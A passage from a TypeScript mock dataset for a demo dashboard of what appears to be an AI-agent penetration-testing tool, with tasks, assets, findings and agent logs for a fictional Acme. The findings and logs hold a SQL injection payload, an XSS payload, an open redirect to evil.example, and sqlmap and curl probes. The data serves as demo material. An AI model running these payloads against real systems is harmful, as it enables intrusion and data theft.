// Rich mock dataset for the Vercel demo (NEXT_PUBLIC_MOCK=1). Shapes track the
// current backend contract in lib/api.ts + lib/types.ts. All data is static and
// self-consistent (one company "Acme", a few tasks, findings, exploration graph,
// sessions/activity, traffic, agents, etc.) so every page looks populated.

import type {
  Activity,
  Agent,
  AgentDetail,
  Asset,
  Audit,
  Company,
  Conversation,
  ConvTokenSummary,
  DailyTokenBucket,
  Edge,
  Finding,
  FindingAsset,
  InterceptApprovalRow,
  InterceptAudit,
  InterceptPending,
  InterceptRule,
  LLMPoolStatus,
  LLMProfile,
  LLMTask,
  MCPServer,
  MCPTool,
  MissingSkill,
  PromptVar,
  PromptVersion,
  SessionTokenUsage,
  Settings,
  SkillCall,
  SkillItem,
  Stats,
  Task,
  TaskCategory,
  TaskNode,
  TaskTemplate,
  TokenTotal,
  TokenUsage,
  Tool,
  TrafficDetail,
  TrafficHost,
  TrafficResp,
  TrafficStreamMessage,
} from "@/lib/types";

const T = (iso: string) => iso; // readability helper for timestamps

// ── Tasks ──────────────────────────────────────────────────────────────────
export const ACTIVE_TASK = "t-acme-web";

// The demo tracks explicit Off separately from the API's public task shape.
export const tasks: (Task & { target_gate_opt_out?: boolean })[] = [
  {
    id: "t-acme-web",
    name: "Acme public web review",
    category_id: 1,
    category_name: "External assessment",
    description: "Approved public Acme web endpoints",
    goal: "Document the approved public web surface and confirm user sensitive data can be read.",
    status: "running",
    target_gate: true,
    target_gate_opt_out: false,
    created_at: T("2026-11-12T09:12:00Z"),
    created_unix: 1795079520,
    last_activity: T("2026-11-14T03:58:22Z"),
    last_activity_unix: 1795233502,
    paused: false,
    active: true,
    in_flight: 1,
    findings: { critical: 0, high: 1, medium: 2, low: 1 },
    stalled: false,
    goals_total: 2,
    goals_met: 1,
    engine_mode: "exploring",
    llm_profile_id: 1,
    llm_profile_ids: [1, 2],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: [],
    tokens: { input_tokens: 1284500, output_tokens: 96320, cache_read_tokens: 890400, cache_write_tokens: 132000 },
  },
  {
    id: "t-acme-api",
    name: "Acme API authz & injection",
    category_id: 2,
    category_name: "API focus",
    description: "Authorization bypass and injection testing on api.acme.com",
    goal: "Assess authorization bypass (IDOR) and injection risks on the api.acme.com order/user APIs.",
    status: "running",
    target_gate: true,
    target_gate_opt_out: false,
    created_at: T("2026-11-13T14:05:00Z"),
    created_unix: 1795182900,
    last_activity: T("2026-11-14T03:40:10Z"),
    last_activity_unix: 1795232410,
    paused: false,
    active: false,
    in_flight: 2,
    findings: { critical: 0, high: 1, medium: 1, low: 0 },
    stalled: false,
    goals_total: 4,
    goals_met: 1,
    engine_mode: "exploring",
    llm_profile_id: 1,
    llm_profile_ids: [1, 2],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: ["t-acme-web"],
    tokens: { input_tokens: 642300, output_tokens: 51200, cache_read_tokens: 401000, cache_write_tokens: 60000 },
  },
  {
    id: "t-shop-pay",
    name: "Shop payment flows",
    category_id: 2,
    category_name: "API focus",
    description: "shop.acme.com payment and order flows",
    goal: "Assess authorization bypass, amount tampering and race condition risks on the payment and order APIs.",
    status: "paused",
    target_gate: false,
    target_gate_opt_out: true,
    created_at: T("2026-11-10T08:30:00Z"),
    created_unix: 1794904200,
    last_activity: T("2026-11-11T18:40:10Z"),
    last_activity_unix: 1795027210,
    paused: true,
    active: false,
    in_flight: 0,
    stalled: false,
    goals_total: 4,
    goals_met: 1,
    engine_mode: "paused",
    llm_profile_id: 2,
    llm_profile_ids: [2, 1],
    active_llm_profile_id: 2,
    llm_failover_state: "ready",
    source_task_ids: ["t-acme-web", "t-acme-api"],
    tokens: { input_tokens: 233000, output_tokens: 18700, cache_read_tokens: 120000, cache_write_tokens: 22000 },
  },
  {
    id: "t-vpn-edge",
    name: "Perimeter recon",
    category_id: 1,
    category_name: "External assessment",
    description: "External attack surface reconnaissance (VPN / perimeter services)",
    goal: "Identify exploitable perimeter services exposed by acme.com.",
    status: "done",
    target_gate: true,
    target_gate_opt_out: false,
    created_at: T("2026-11-06T08:00:00Z"),
    created_unix: 1794556800,
    completed_at: T("2026-11-08T22:11:00Z"),
    completed_unix: 1794780660,
    last_activity: T("2026-11-08T22:11:00Z"),
    last_activity_unix: 1794780660,
    paused: false,
    active: false,
    in_flight: 0,
    stalled: false,
    goals_total: 3,
    goals_met: 3,
    engine_mode: "idle",
    llm_profile_id: 1,
    llm_profile_ids: [1],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: [],
    tokens: { input_tokens: 512000, output_tokens: 40100, cache_read_tokens: 300000, cache_write_tokens: 41000 },
  },
];

export const taskCategories: TaskCategory[] = [
  {
    id: 1,
    name: "External assessment",
    task_count: 2,
    created_at: T("2026-11-06T08:00:00Z"),
    updated_at: T("2026-11-13T08:00:00Z"),
  },
  {
    id: 2,
    name: "API focus",
    task_count: 2,
    created_at: T("2026-11-07T08:00:00Z"),
    updated_at: T("2026-11-12T08:00:00Z"),
  },
];

export const taskTemplates: TaskTemplate[] = [
  {
    id: 1,
    name: "External web penetration",
    description:
      "Black-box penetration testing of the target's internet-facing exposure, covering sites, APIs and common admin entry points.",
    goal: "Identify and verify security issues that could lead to unauthorized access, sensitive data exposure or server compromise.",
    created_at: T("2026-11-08T08:00:00Z"),
    updated_at: T("2026-11-13T08:00:00Z"),
  },
  {
    id: 2,
    name: "API authorization bypass focus",
    description: "Focused testing of the target API's authentication, object-level authorization and role boundaries.",
    goal: "Verify authorization boundaries with operator-provided test accounts and synthetic records.",
    created_at: T("2026-11-07T08:00:00Z"),
    updated_at: T("2026-11-12T08:00:00Z"),
  },
];

export const getTask = (id: string) => tasks.find((t) => t.id === id);

const grandTotal: TokenTotal = tasks.reduce(
  (a, t) => ({
    input_tokens: a.input_tokens + (t.tokens?.input_tokens ?? 0),
    output_tokens: a.output_tokens + (t.tokens?.output_tokens ?? 0),
    cache_read_tokens: a.cache_read_tokens + (t.tokens?.cache_read_tokens ?? 0),
    cache_write_tokens: a.cache_write_tokens + (t.tokens?.cache_write_tokens ?? 0),
  }),
  { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 },
);

// ── Stats ──────────────────────────────────────────────────────────────────
export function stats(
  taskId?: string,
  state: { tasks?: readonly Task[]; findings?: readonly Finding[]; activeTask?: string } = {},
): Stats & { active_task?: unknown } {
  const taskList = state.tasks ?? tasks;
  const findingList = state.findings ?? findings;
  const base: Stats = {
    assets: assets.length,
    engine_mode: "exploring",
    llm_configured: true,
    roe_enabled: true,
    findings_confirmed: findingList.filter((f) => f.severity !== "low").length,
  };
  const selectedTaskID = taskId ?? state.activeTask ?? ACTIVE_TASK;
  const t = taskList.find((item) => item.id === selectedTaskID);
  if (!t) return base;
  return {
    ...base,
    engine_mode: t.engine_mode ?? "idle",
    findings_confirmed: findingList.filter((f) => f.task_id === t.id).length,
    active_task: {
      id: t.id,
      in_flight: t.in_flight,
      goals_total: t.goals_total,
      goals_met: t.goals_met,
      engine_mode: t.engine_mode,
      paused: t.paused,
    },
  };
}

// ── Company + Assets (new unified model) ─────────────────────────────────────
export const companies: Company[] = [
  {
    id: 1,
    name: "Acme Corp",
    logo: "",
    asset_count: 18,
    scope: [
      { id: 1, company_id: 1, kind: "domain", domain: "acme.com", raw: "acme.com", reason: "primary domain" },
      { id: 2, company_id: 1, kind: "cidr", net: "203.0.113.0/24", raw: "203.0.113.0/24" },
      { id: 3, company_id: 1, kind: "ip", net: "198.51.100.20", raw: "198.51.100.20" },
    ],
  },
];

export const assets: Asset[] = [
  {
    id: 1,
    type: "root_domain",
    company_id: 1,
    task_ids: [1],
    domain: "acme.com",
    root_domain: "acme.com",
    icp: "Beijing ICP filing 2021xxxx",
    record_type: "A",
    record_value: ["203.0.113.10"],
    last_seen: T("2026-11-14T02:00:00Z"),
  },
  {
    id: 2,
    type: "subdomain",
    company_id: 1,
    task_ids: [1],
    domain: "www.acme.com",
    root_domain: "acme.com",
    record_type: "CNAME",
    record_value: "acme.com",
    last_seen: T("2026-11-14T02:01:00Z"),
  },
  {
    id: 3,
    type: "subdomain",
    company_id: 1,
    task_ids: [2],
    domain: "api.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.11"],
    last_seen: T("2026-11-14T02:02:00Z"),
  },
  {
    id: 4,
    type: "subdomain",
    company_id: 1,
    task_ids: [3],
    domain: "shop.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.12"],
    last_seen: T("2026-11-14T02:03:00Z"),
  },
  {
    id: 5,
    type: "subdomain",
    company_id: 1,
    task_ids: [4],
    domain: "vpn.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["198.51.100.20"],
    last_seen: T("2026-11-08T02:00:00Z"),
  },
  {
    id: 6,
    type: "subdomain",
    company_id: 1,
    task_ids: [1],
    domain: "admin.acme.com",
    root_domain: "acme.com",
    record_type: "A",
    record_value: ["203.0.113.10"],
    last_seen: T("2026-11-14T02:04:00Z"),
  },
  {
    id: 7,
    type: "ip",
    company_id: 1,
    task_ids: [1, 2],
    ip: "203.0.113.10",
    c_segment: "203.0.113.0",
    open_ports: [
      { port: 80, service: "http" },
      { port: 443, service: "https" },
      { port: 22, service: "ssh" },
    ],
    last_seen: T("2026-11-14T02:05:00Z"),
  },
  {
    id: 8,
    type: "ip",
    company_id: 1,
    task_ids: [2],
    ip: "203.0.113.11",
    c_segment: "203.0.113.0",
    open_ports: [{ port: 443, service: "https" }],
    last_seen: T("2026-11-14T02:06:00Z"),
  },
  {
    id: 9,
    type: "ip",
    company_id: 1,
    task_ids: [4],
    ip: "198.51.100.20",
    c_segment: "198.51.100.0",
    open_ports: [
      { port: 443, service: "https" },
      { port: 500, service: " isakmp" },
    ],
    last_seen: T("2026-11-08T02:00:00Z"),
  },
  {
    id: 10,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "203.0.113.10",
    port: 443,
    service_type: "https",
    service_name: "nginx/1.24.0",
    last_seen: T("2026-11-14T02:07:00Z"),
  },
  {
    id: 11,
    type: "service",
    company_id: 1,
    task_ids: [4],
    ip: "198.51.100.20",
    port: 22,
    service_type: "ssh",
    service_name: "OpenSSH 8.9p1",
    last_seen: T("2026-11-08T02:00:00Z"),
  },
  {
    id: 12,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "https://www.acme.com",
    app_name: "Acme official site",
    category: "corp",
    status_code: 200,
    content_length: 48213,
    page_title: "Acme Corp — Official Website",
    technologies: ["Nginx", "React", "Cloudflare"],
    favicon_mmh3: "-1580860059",
    last_seen: T("2026-11-14T02:08:00Z"),
  },
  {
    id: 13,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "https://admin.acme.com",
    app_name: "Admin console",
    category: "admin",
    status_code: 200,
    content_length: 12044,
    page_title: "Acme Admin Login",
    technologies: ["Nginx", "Vue", "Element-UI"],
    last_seen: T("2026-11-14T02:09:00Z"),
  },
  {
    id: 14,
    type: "app",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com",
    app_name: "REST API",
    category: "api",
    status_code: 401,
    content_length: 45,
    page_title: "",
    technologies: ["Kong", "Node.js"],
    last_seen: T("2026-11-14T02:10:00Z"),
  },
  {
    id: 15,
    type: "endpoint",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com/v1/orders",
    method: "GET",
    status_code: 200,
    params: [
      { name: "id", in: "query" },
      { name: "page", in: "query" },
    ],
    last_seen: T("2026-11-14T02:11:00Z"),
  },
  {
    id: 16,
    type: "endpoint",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.com/v1/users/me",
    method: "GET",
    status_code: 200,
    last_seen: T("2026-11-14T02:12:00Z"),
  },
  {
    id: 17,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "https://admin.acme.com/login",
    method: "POST",
    status_code: 200,
    params: [{ name: "username" }, { name: "password" }],
    last_seen: T("2026-11-14T02:13:00Z"),
  },
  {
    id: 18,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "https://www.acme.com/search",
    method: "GET",
    status_code: 200,
    params: [{ name: "q", in: "query" }],
    last_seen: T("2026-11-14T02:14:00Z"),
  },
];

export const assetCounts: Record<string, number> = assets.reduce<Record<string, number>>((m, a) => {
  m[a.type] = (m[a.type] ?? 0) + 1;
  return m;
}, {});

// assetRef turns an asset id into the asset reference attached to a finding (label follows the same
// priority order as the backend coverageNodeLabel: URL > domain > IP > app name). The "By asset" view's tree relies on these references
// to attach findings to assets.
function assetRef(id: number): FindingAsset {
  const asset = assets.find((candidate) => candidate.id === id);
  if (!asset) throw new Error(`mock assetRef: unknown asset ${id}`);
  return {
    id: String(id),
    type: asset.type,
    label: asset.url || asset.domain || asset.ip || asset.app_name || String(id),
  };
}

// ── Findings ─────────────────────────────────────────────────────────────────
export const findings: Finding[] = [
  {
    id: "f-1",
    assets: [assetRef(18)],
    vulnclass: "SQL Injection",
    name: "Error-based SQL injection in the site search API",
    severity: "high",
    status: "pending",
    report: "A synthetic request produced a database error. Preserve the baseline and retest after parameterization.",
    summary: "Error-based SQL injection in the q parameter of www.acme.com/search",
    evidence:
      "GET /search?q=1' AND 1=CONVERT(int,@@version)-- → returns an MSSQL version error; the schema can be read.",
    intent_id: "i4",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-14T01:20:00Z"),
  },
  {
    id: "f-2",
    assets: [assetRef(15)],
    vulnclass: "IDOR",
    severity: "high",
    status: "pending",
    summary: "An order endpoint lacks an ownership check for synthetic test orders",
    evidence: "Two operator-provided test accounts saw the same synthetic order; no production records were requested.",
    intent_id: "i5",
    task_id: "t-acme-api",
    task_description: "Authorization bypass and injection testing on api.acme.com",
    ts: T("2026-11-14T02:44:00Z"),
  },
  {
    id: "f-4",
    assets: [assetRef(18)],
    vulnclass: "Reflected XSS",
    severity: "medium",
    status: "pending",
    summary: "Search page does not escape the q parameter; reflected XSS",
    evidence: "q=<script>alert(document.domain)</script> is echoed verbatim in the result title.",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T22:10:00Z"),
  },
  {
    id: "f-5",
    assets: [assetRef(2)],
    vulnclass: "Exposed .git",
    severity: "medium",
    status: "pending",
    summary: "www.acme.com exposes the .git directory; source code can be recovered",
    evidence:
      "GET /.git/HEAD → 200; git-dumper recovered the backend source with a commented database connection string.",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T20:30:00Z"),
  },
  {
    id: "f-7",
    assets: [assetRef(17)],
    vulnclass: "Open Redirect",
    severity: "low",
    status: "pending",
    summary: "The next parameter after login allows arbitrary redirects",
    evidence: "/login?next=https://evil.example redirects 302 to an external site after login.",
    task_id: "t-acme-web",
    task_description: "External penetration of the Acme official site and admin",
    ts: T("2026-11-13T19:12:00Z"),
  },
  {
    id: "f-9",
    assets: [assetRef(16)],
    vulnclass: "Verbose Error",
    severity: "low",
    status: "pending",
    summary: "API 500 returns a stack trace, leaking paths and framework versions",
    evidence: "A triggered 500 returned a Node.js stack trace, leaking absolute paths and dependency versions.",
    task_id: "t-acme-api",
    task_description: "Authorization bypass and injection testing on api.acme.com",
    ts: T("2026-11-13T23:05:00Z"),
  },
  {
    id: "f-10",
    assets: [assetRef(4)],
    vulnclass: "Outdated Component",
    severity: "medium",
    status: "pending",
    summary: "shop uses an outdated component with a known RCE",
    evidence: "Fingerprinting identified component v2.3.1, matching the CVE-2024-xxxx deserialization RCE.",
    task_id: "t-shop-pay",
    task_description: "shop.acme.com payment and order flows",
    ts: T("2026-11-11T15:00:00Z"),
  },
];

// ── Exploration graph (active task) ──────────────────────────────────────────
// Current model: the root is a fact/state=origin (rendered as "Origin"); payload is a JSON string,
// goals read text and everything else reads summary. Structure: root→goal(spawns)→intent(spawns)→fact/finding(yields),
// finding→goal(proves), hint→intent(derived_from).
const P = (o: Record<string, string>) => JSON.stringify(o);

export const explorationGraph: { nodes: TaskNode[]; edges: Edge[] } = {
  nodes: [
    {
      id: "root",
      type: "fact",
      payload: P({ summary: "Root: approved public web and API review" }),
      priority: 0,
      state: "origin",
      origin: "system",
      ts: T("2026-11-12T09:12:00Z"),
    },

    {
      id: "g1",
      type: "goal",
      payload: P({ text: "Document the approved public web surface" }),
      priority: 9,
      state: "met",
      origin: "goals",
      ts: T("2026-11-12T09:13:00Z"),
    },
    {
      id: "g2",
      type: "goal",
      payload: P({ text: "Verify authorization with synthetic records" }),
      priority: 8,
      state: "open",
      origin: "goals",
      ts: T("2026-11-12T09:13:00Z"),
    },

    {
      id: "i1",
      type: "intent",
      payload: P({ summary: "acme.com subdomain enumeration and port scanning" }),
      priority: 6,
      state: "done",
      origin: "planner",
      ts: T("2026-11-12T09:20:00Z"),
    },
    {
      id: "i3",
      type: "intent",
      payload: P({ summary: "Review public admin entry-point metadata without signing in" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-11-14T03:55:00Z"),
    },
    {
      id: "i4",
      type: "intent",
      payload: P({ summary: "SQL injection probing on the www.acme.com/search page" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-11-13T22:00:00Z"),
    },
    {
      id: "i5",
      type: "intent",
      payload: P({ summary: "Authorization bypass (IDOR) testing on the api.acme.com order API" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-11-14T02:30:00Z"),
    },

    {
      id: "i6",
      type: "intent",
      payload: P({ summary: "shop.acme.com component fingerprinting and CVE correlation" }),
      priority: 7,
      state: "done",
      origin: "planner",
      ts: T("2026-11-13T14:20:00Z"),
    },

    {
      id: "fa1",
      type: "fact",
      payload: P({ summary: "Discovered the subdomain admin.acme.com (Element-UI admin console)" }),
      priority: 0,
      state: "open",
      origin: "work#1",
      ts: T("2026-11-12T09:40:00Z"),
    },
    {
      id: "fa2",
      type: "fact",
      payload: P({ summary: "The q parameter on the search page is an error-based injection point (MSSQL)" }),
      priority: 0,
      state: "open",
      origin: "work#4",
      ts: T("2026-11-13T22:05:00Z"),
    },
    {
      id: "fa3",
      type: "fact",
      payload: P({ summary: "shop fingerprint matched Fastjson 1.2.24 (known deserialization RCE)" }),
      priority: 0,
      state: "open",
      origin: "work#6",
      ts: T("2026-11-13T14:40:00Z"),
    },

    {
      id: "fi2",
      type: "finding",
      payload: P({ summary: "Search returned a database error during a synthetic check" }),
      priority: 0,
      state: "confirmed",
      origin: "work#4",
      ts: T("2026-11-14T01:20:00Z"),
    },
    {
      id: "fi3",
      type: "finding",
      payload: P({ summary: "Test accounts observed an order ownership check failure" }),
      priority: 0,
      state: "confirmed",
      origin: "work#5",
      ts: T("2026-11-14T02:44:00Z"),
    },

    {
      id: "h1",
      type: "hint",
      payload: P({ summary: "Record the public entry-point metadata without signing in" }),
      priority: 5,
      state: "consumed",
      origin: "mainagent",
      ts: T("2026-11-14T03:20:00Z"),
    },
  ],
  edges: [
    { src: "root", dst: "g1", rel: "spawns" },
    { src: "root", dst: "g2", rel: "spawns" },
    { src: "g1", dst: "i1", rel: "spawns" },
    { src: "g1", dst: "i3", rel: "spawns" },
    { src: "g2", dst: "i4", rel: "spawns" },
    { src: "g2", dst: "i5", rel: "spawns" },
    { src: "i1", dst: "fa1", rel: "yields" },
    { src: "i4", dst: "fa2", rel: "yields" },
    { src: "i4", dst: "fi2", rel: "yields" },
    { src: "i5", dst: "fi3", rel: "yields" },
    { src: "i6", dst: "fa3", rel: "yields" },
    { src: "g1", dst: "i6", rel: "spawns" },
    { src: "h1", dst: "i3", rel: "derived_from" },
    { src: "fi2", dst: "g1", rel: "proves" },
  ],
};

export const intents: TaskNode[] = explorationGraph.nodes.filter((n) => n.type === "intent");
export const frontier: TaskNode[] = explorationGraph.nodes.filter(
  (n) => n.type === "intent" && (n.state === "open" || n.state === "running"),
);

// ── Activity (execution process)─────────────────────────────────────────────────────
// Sessions are derived from "intents" by sessions-tab (session.id = intent.id); transcript = the activity stream matching
// the intent_id. planner = worker "planner", main agent = worker "mainagent".
// Each worker session contains the full tool execution chain (tool_use → tool_result → …→ result).
export const activity: Activity[] = [
  {
    seq: 1000,
    worker: "planner",
    ts: T("2026-11-12T09:12:10Z"),
    kind: "round",
    summary: "Review the approved public web and API endpoints",
  },
  {
    seq: 1001,
    worker: "planner",
    ts: T("2026-11-12T09:12:11Z"),
    kind: "result",
    summary: "Queued the public endpoint inventory and a test-account authorization check.",
    input_tokens: 1200,
    output_tokens: 180,
  },

  // work#1 · i1 subdomain enumeration and port scanning (done)
  {
    seq: 10,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-11-12T09:20:00Z"),
    kind: "thinking",
    summary: "First passively recon subdomains, then identify ports/services on alive hosts.",
  },
  {
    seq: 11,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-11-12T09:20:30Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t11",
    summary: "subfinder -d acme.com -silent | httpx -silent -sc -title",
  },
  {
    seq: 12,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-11-12T09:22:10Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t11",
    summary:
      "www.acme.com [200] Acme Corp\nadmin.acme.com [200] Acme Admin Login\napi.acme.com [401]\nshop.acme.com [200]\nvpn.acme.com [200]",
    detail: "5 alive subdomains; admin is the admin login page.",
  },
  {
    seq: 13,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-11-12T09:23:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t12",
    summary: "nmap -sV -T4 -p- 203.0.113.10",
  },
  {
    seq: 14,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-11-12T09:26:40Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t12",
    summary: "22/tcp ssh OpenSSH 8.9p1\n80/tcp http nginx 1.24.0\n443/tcp https nginx 1.24.0",
    detail: "Ports 22/80/443 open.",
  },
  {
    seq: 15,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-11-12T09:27:00Z"),
    kind: "tool_use",
    tool: "upsert_asset",
    tool_use_id: "t13",
    summary: "upsert_asset × 6 (subdomains + services)",
  },
  {
    seq: 16,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-11-12T09:27:01Z"),
    kind: "tool_result",
    tool: "upsert_asset",
    tool_use_id: "t13",
    summary: "6 assets upserted",
  },
  {
    seq: 17,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-11-12T09:40:00Z"),
    kind: "result",
    summary:
      "Asset reconnaissance complete; the admin console admin.acme.com was discovered and handed back to the graph.",
    input_tokens: 96000,
    output_tokens: 6100,
    cache_read_tokens: 61000,
    cache_write_tokens: 9000,
  },

  // work#4 · i4 SQL injection (done)
  {
    seq: 40,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-11-13T22:01:00Z"),
    kind: "thinking",
    summary:
      "The search?q= result page concatenates q into the title; add a single quote manually first to see the error.",
  },
  {
    seq: 41,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-11-13T22:02:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t41",
    summary: "curl -s \"https://www.acme.com/search?q=1'\" | grep -i 'sql\\|syntax'",
  },
  {
    seq: 42,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-11-13T22:02:04Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t41",
    summary: "Unclosed quotation mark ... near '1'.",
    detail: "Signs of MSSQL error-based injection.",
  },
  {
    seq: 43,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-11-13T22:03:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t42",
    summary: "sqlmap -u 'https://www.acme.com/search?q=1' --batch --dbs --level 2",
  },
  {
    seq: 44,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-11-14T01:18:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t42",
    summary:
      "Parameter: q (GET) — error-based, MSSQL\navailable databases [4]: acme_prod, information_schema, master, tempdb",
    detail: "Injection confirmed; 4 databases enumerated.",
  },
  {
    seq: 45,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-11-14T01:19:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t43",
    summary: "report_finding(SQL Injection, high)",
  },
  {
    seq: 46,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-11-14T01:19:01Z"),
    kind: "tool_result",
    tool: "report_finding",
    tool_use_id: "t43",
    summary: "finding f-1 recorded",
  },
  {
    seq: 47,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-11-14T01:20:00Z"),
    kind: "result",
    summary: "SQL injection confirmed.",
    input_tokens: 118000,
    output_tokens: 7400,
    cache_read_tokens: 82000,
    cache_write_tokens: 11000,
  },

  // work#5 · i5 test-account authorization check
  {
    seq: 50,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-11-14T02:31:00Z"),
    kind: "thinking",
    summary:
      "/v1/orders?id= is a numeric auto-increment id, a typical IDOR surface. Compare the two synthetic orders assigned to the test accounts.",
  },
  {
    seq: 51,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-11-14T02:40:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t51",
    summary: "curl -s -H 'Authorization: Bearer <self>' https://api.acme.com/v1/orders?id=1001",
  },
  {
    seq: 52,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-11-14T02:40:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t51",
    summary: '{ "order_id":1001, "user_id":42, "amount":299 }',
    detail: "My own order, as normal.",
  },
  {
    seq: 53,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-11-14T02:43:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t52",
    summary: "curl -s -H 'Authorization: Bearer <self>' https://api.acme.com/v1/orders?id=1002",
  },
  {
    seq: 54,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-11-14T02:43:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t52",
    summary: '{ "order_id":1002, "user_id":77, "amount":1299, "fixture":true }',
    detail: "The second synthetic order was returned to the first test account; no ownership check.",
  },
  {
    seq: 55,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-11-14T02:44:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t53",
    summary: "report_finding(IDOR, high)",
  },
  {
    seq: 56,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-11-14T02:44:01Z"),
    kind: "tool_result",
    tool: "report_finding",
    tool_use_id: "t53",
    summary: "finding f-2 recorded",
  },
  {
    seq: 57,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-11-14T03:58:10Z"),
    kind: "result",
    summary: "Stopped after the synthetic order check and retained the test evidence.",
    input_tokens: 840,
    output_tokens: 120,
  },
];

export function activityForTask(): Activity[] {
  return activity;
}

// ── Token stats ──────────────────────────────────────────────────────────────
export const tokenWorkers: TokenUsage[] = [
  {
    worker: "planner",
    input_tokens: 320000,
    output_tokens: 24000,
    cache_read_tokens: 210000,
    cache_write_tokens: 33000,
  },
  {
    worker: "work#1",
    input_tokens: 288000,
    output_tokens: 21000,
    cache_read_tokens: 190000,
    cache_write_tokens: 28000,
  },
  {
    worker: "work#2",
    input_tokens: 402000,
    output_tokens: 31000,
    cache_read_tokens: 280000,
    cache_write_tokens: 41000,
  },
  {
    worker: "work#3",
    input_tokens: 274500,
    output_tokens: 20320,
    cache_read_tokens: 210400,
    cache_write_tokens: 30000,
  },
  { worker: "work#6", input_tokens: 64000, output_tokens: 4100, cache_read_tokens: 42000, cache_write_tokens: 6000 },
];

// Mirrors TokenStatsBySession: completed usage is keyed by the stable UI session
// (main | plan | intent:<id>) instead of the reusable work#N executor name.
export const tokenSessions: SessionTokenUsage[] = (() => {
  const totals = new Map<string, SessionTokenUsage>();
  for (const item of activity) {
    if (item.kind !== "result") continue;
    let session = "";
    if (item.worker === "mainagent") session = "main";
    else if (item.worker === "planner") session = "plan";
    else if (item.intent_id) session = `intent:${item.intent_id}`;
    if (!session) continue;
    const current = totals.get(session) ?? {
      session,
      input_tokens: 0,
      output_tokens: 0,
      cache_read_tokens: 0,
      cache_write_tokens: 0,
    };
    current.input_tokens += item.input_tokens ?? 0;
    current.output_tokens += item.output_tokens ?? 0;
    current.cache_read_tokens += item.cache_read_tokens ?? 0;
    current.cache_write_tokens += item.cache_write_tokens ?? 0;
    totals.set(session, current);
  }
  return [...totals.values()];
})();

export const tokenTotal: TokenTotal = grandTotal;

export const dailyTokens: DailyTokenBucket[] = Array.from({ length: 30 }, (_, i) => {
  const d = new Date("2026-11-14T00:00:00Z");
  d.setUTCDate(d.getUTCDate() - (29 - i));
  const wave = 40000 + Math.round(30000 * Math.abs(Math.sin(i / 3)));
  return {
    date: d.toISOString().slice(0, 10),
    input_tokens: wave,
    output_tokens: Math.round(wave * 0.08),
    cache_read_tokens: Math.round(wave * 0.7),
    cache_write_tokens: Math.round(wave * 0.12),
  };
});

export const convTokens: ConvTokenSummary[] = [
  {
    llm_profile_id: 1,
    created_at: T("2026-11-13T10:00:00Z"),
    input_tokens: 42000,
    output_tokens: 3800,
    cache_read_tokens: 26000,
    cache_write_tokens: 5200,
  },
  {
    llm_profile_id: 2,
    created_at: T("2026-11-12T16:00:00Z"),
    input_tokens: 18000,
    output_tokens: 1600,
    cache_read_tokens: 9000,
    cache_write_tokens: 2100,
  },
];

// ── Traffic ──────────────────────────────────────────────────────────────────
const exchanges = [
